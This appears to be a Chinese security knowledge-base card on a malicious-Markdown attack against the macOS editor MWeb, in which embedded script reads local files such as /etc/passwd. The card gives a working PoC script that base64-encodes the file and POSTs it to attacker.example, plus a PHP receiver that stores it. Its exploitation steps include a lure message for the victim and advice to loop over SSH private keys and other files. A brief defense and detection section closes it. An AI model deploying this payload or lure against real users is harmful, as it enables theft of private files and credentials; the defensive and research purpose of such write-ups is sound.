---
id: web-generic-xss-mweb-khtml-markdown-script-xhr-file-read-exfil
title: MWeb for macOS 打开恶意 Markdown：KHTML 引擎不拦 script，file:// 源下同步 XHR 读 /etc/passwd 并 base64 表单外带
type: scenario
domain: web
path: web/generic/xss
technique: mweb-markdown-khtml-script-xhr-file-scheme-local-file-read-form-exfil
tags:
- xss
- desktop
- markdown
- khtml
- file-protocol
- xhr
- local-file-read
- exfil
- macos
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1348
  verified_at: '2026-12-17T06:31:56+08:00'
  notes: 已对照原文全文与图片01/02/04/08核对：MWeb 编辑区 <script src=...Cookie.js> 在预览执行（img01），回连日志 location/toplocation=file:///Users/CoolCat/Library/Containers/com.coderforart.MWeb/Data/Documents/mainlib/docs/（img01）、UA 含 AppleWebKit/605.1.15 (KHTML, like Gecko)（img02）、原文字面 alert() 执行不了、HTML 标签可执行、进阶 jsEXP 同步 XHR file:///etc/passwd + 自定义 BASE64 + 动态 form POST 到 /mweb/file.php 与 PHP base64_decode($_POST["file"]) 追加 file.txt（content 代码块逐字）、接收端宝塔编辑器 mweb/file.txt 显示完整 macOS /etc/passwd（img04）、img08 为 /Users/wing/Downloads/ 回连，均与卡片一致；原文无 CVE、未写版本号，未设 affected_versions 正确。与 web-generic-xss-xhr-file-protocol-local-file-read 同 sink 但不同环境（桌面客户端 file:// 源 vs http(s) 页面 XSS+管理员机器人），dedup_review 成立；dedup 其余候选为 related/new，非同链；dup-scan.json 未涉及本卡。domain=web 与 path 首段一致，无 CTF/比赛名、无 sources/source_url。
url: /docs/web/generic/xss/web-generic-xss-mweb-khtml-markdown-script-xhr-file-read-exfil/
draft: false
kb_aliases:
- MWeb XSS
- MWeb 任意文件读取
- MWeb Markdown XSS
- KHTML XSS Markdown
- file:// XHR 本地文件读取
- Markdown 客户端 XSS 窃取文件
- MWeb 文件窃取
---

## 一句话结论

MWeb for Mac（`com.coderforart.MWeb`）用 WebKit/KHTML 引擎渲染 Markdown、且不禁止内嵌 `<script>`：把带脚本的 `.md` 文件发给受害者，对方在 MWeb 里正常点开即执行 JS（页面源为 `file:///Users/<user>/Library/Containers/com.coderforart.MWeb/Data/Documents/mainlib/docs/`）；该 file:// 源下 `XMLHttpRequest` 同步 GET `file:///etc/passwd` 直接拿到本地文件内容，再用 BASE64 编码 + 动态表单 POST 外带到攻击者 PHP 接收端——打开一个 Markdown 文件即任意本地文件窃取。

## 原理

- **渲染引擎不拦脚本**：MWeb 预览按 HTML 渲染 Markdown，`<script src=...>`、内联脚本以及 `<html>`/`<h1>`/`<pre>` 等标签都会被执行（原文在编辑区写 HTML 标签，预览区逐条渲染）。XSS 回连请求的 UA 为 `Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_3) AppleWebKit/605.1.15 (KHTML, like Gecko)`，含 KHTML 字样 → 判断 MWeb 使用 KHTML 系列 WebKit 引擎。`alert()` 不弹（被限制），但脚本加载、DOM 操作照常执行。
- **页面源是 file://**：回连数据里的 `location`/`toplocation` 为 `file:///Users/<user>/Library/Containers/com.coderforart.MWeb/Data/Documents/mainlib/docs/`。页面本身以 `file://` 加载，XHR 读本地文件属同协议、不受跨源限制（与 http(s) 页面发 file:// XHR 被浏览器拦截不同）。
- **读取本地文件**：`xhr.open('GET','file:///etc/passwd',false)` 同步请求，`xhr.send()` 后 `responseText` 即文件内容（macOS 上 `/etc/passwd` 可读；用户目录下的私钥、配置同样可读）。
- **外带**：响应可能含非 ASCII/换行，原文用自带 BASE64 编码器（把 UTF-8 字节编成 base64）处理后，动态创建 `<form method=post>` + 隐藏 textarea `file=<base64>` 提交到攻击者服务器；接收端 PHP `base64_decode($_POST["file"])` 追加写入 `file.txt`。原文实测把受害 Mac 的 `/etc/passwd` 完整写到了接收端 `mweb/file.txt`（截图显示 nobody/root/daemon/_appstore 等 passwd 行）。
- **投递方式**：把恶意 `.md` 用聊天工具发给目标，对方「正常点开文件」即可触发（原文演示发给 wing 师傅 83 字节的 `MWeb XSS.md`，对方从 Downloads 目录打开后立刻收到回连，location 为 `file:///Users/wing/Downloads/`）。

## 触发条件

- 受害者在 macOS 上使用 MWeb for Mac 打开攻击者提供的 `.md`（原文未标具体版本号；不知晓“打开即执行脚本”）。
- 该版本对 Markdown 内嵌 HTML/JS 不过滤（`<script>`、`<a onclick>` 等可执行）。
- 攻击者能接收外连（HTTP 服务），且外带数据可 base64 后以 POST 表单发出。
- 目标本地存在可读的敏感文件（`/etc/passwd`、`~/.ssh/id_rsa`、应用配置等）。

## 利用步骤

1. 制作 payload `.md`：内联 `<script>` 同步 XHR 读 `file:///etc/passwd`，base64 后动态 form POST 到攻击者接收端。
2. 通过聊天/邮件把 `.md` 发给目标（原文话术：「我测试个小漏洞 只需要你正常点开文件就好了」）。
3. 目标在 MWeb 中打开该文件 → 脚本执行 → 接收端收到 POST，PHP 解码追加写入 `file.txt`。
4. 读取回传内容；把路径换成 `~/.ssh/id_rsa`、`~/Library/...` 等逐个/循环窃取。
5. `alert()` 被禁不影响执行，可用 XSS 回连平台日志确认（原文即由回连日志发现该 XSS）。

## PoC

```html
<!-- 恶意 .md 的内容（精简版；原文另有自定义 BASE64 编码器处理非 ASCII） -->
<script>
function sendGet(url, cb){
  var x = new XMLHttpRequest();
  x.open('GET', url, false); // 同步
  x.send();
  cb(x.responseText);
}
function post(url, params){
  var f = document.createElement('form');
  f.action = url; f.method = 'post'; f.style.display = 'none';
  for (var k in params){
    var t = document.createElement('textarea'); t.name = k; t.value = params[k];
    f.appendChild(t);
  }
  document.body.appendChild(f); f.submit();
}
sendGet('file:///etc/passwd', function(r){
  post('https://attacker.example/mweb/file.php', {file: btoa(r)});
});
</script>
```

接收端：

```php
<?php
$data = base64_decode($_POST["file"]);
file_put_contents('file.txt', $data, FILE_APPEND);
```

说明：原文用自定义 BASE64 编码器（`btoa` 对非 Latin1 字符会抛错）对 `file:///etc/passwd` 的响应编码后外带；截图显示接收端 `mweb/file.txt` 得到完整 passwd 内容。未复跑。

## 变体与关联

- 关联：[[web-generic-xss-xhr-file-protocol-local-file-read]]（同 sink 的浏览器/管理端 XSS 卡：http 页面 XSS + 管理员机器人；本卡为桌面 Markdown 客户端、file:// 源、受害者本人打开文件，触发与环境不同）。
- 关联：[[web-generic-xss-typora-cve-2023-2317-typora-protocol-updater-dom-xss-reqnode-rce]]（另一款 Markdown 客户端 Typora 打开即 RCE）、[[desktop-client-xss-showsavefilepicker-bat-rce]]、[[web-generic-xss-electron-nodeintegration-renderer-rce]]。
- 同文另一卡：[[web-generic-xss-mweb-file-scheme-link-autoclick-launch-app-pseudo-rce]]（file:// 链接自动点击拉起本机应用）；原文称若在 Windows 上其他 Markdown 编辑器出现同类问题，可结合 js 执行 cmd 化为真 RCE。
- 变体：外带通道可换 `new Image().src`、`fetch`（视引擎支持）；读取可循环多个 `file://` 路径；「file:// 源 XHR 可读本地文件」这一条件在桌面 WebView 类 Markdown/笔记客户端中普遍值得测试。

## 检测与防御

- 客户端：Markdown 渲染做白名单 sanitize，禁 `<script>`、事件属性与 `javascript:`/`file:` URL；关闭 WebView 的 file:// 访问或把内容放到无敏感文件的沙箱；对打开来源不明的 `.md` 给出警告。
- 用户：不要直接打开陌生人发来的 `.md`/富文本文件，先以纯文本查看。
- 检测：Markdown 渲染进程发起 `file://` 本地文件请求、随后的异常外连 POST（大块 base64）；接收端特征；进程对 `/etc/passwd` 等系统文件的异常读取。
